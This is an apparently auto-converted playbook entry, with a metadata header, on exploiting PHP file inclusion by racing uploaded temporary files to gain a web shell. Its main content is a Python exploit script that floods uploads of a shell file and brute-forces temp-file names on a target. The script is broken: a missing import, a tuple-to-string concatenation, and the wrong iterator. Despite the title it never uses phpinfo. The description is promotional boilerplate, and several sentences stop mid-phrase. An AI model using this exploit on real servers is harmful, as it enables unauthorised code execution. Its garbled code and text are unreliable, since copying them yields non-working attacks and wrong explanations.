---
id: challenge-lfi2rce-via-phpinfo-6f1416
name: lfi2rce via phpinfo
description: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. To exploit this vulnerability you need: A LFI vulnerability, a page where phpinfo
category: web
triggers: [lfi2rce via phpinfo, lfi, unknown, lfi2rce, phpinfo]
tools: [python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-a6167cc3f03c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# lfi2rce via phpinfo

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-a6167cc3f03c.json` (`TECH-FC6EDDE8BA8E2186`)
**Source validation:** `imported`

## When to use

- lfi2rce via phpinfo
- lfi
- Unknown

## Steps

### 1. Theory

If uploads are allowed in PHP and you try to upload a file, this files is stored in a temporal directory until the server has finished processing the request, then this temporary files is deleted. Then, if have found a LFI vulnerability in the web server you can try to guess the name of the temporary file created and exploit a RCE accessing the temporary file before it is deleted. In Windows the files are usually stored in C:\Windows\temp\php In linux the name of the file use to be random and lo

```python
import itertools
import requests
import sys

print('[+] Trying to win the race')
f = {'file': open('shell.php', 'rb')}
for _ in range(4096 * 4096):
    requests.post('http://target.com/index.php?c=index.php', f)

print('[+] Bruteforcing the inclusion')
for fname in itertools.combinations(string.ascii_letters + string.digits, 6):
    url = 'http://target.com/index.php?c=/tmp/php' + fname
    r = requests.get(url)
    if 'load average' in r.text:  # <?php echo system('uptime');
        print('[+] We have got a shell: ' + url)
        sys.exit(0)

print('[x] Something went wrong, please try again')
```

**Expected:** returned (where the name of the temporary file is) and try to access the temp file before the php server deletes the file exploiting a LFI vulnerability.

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
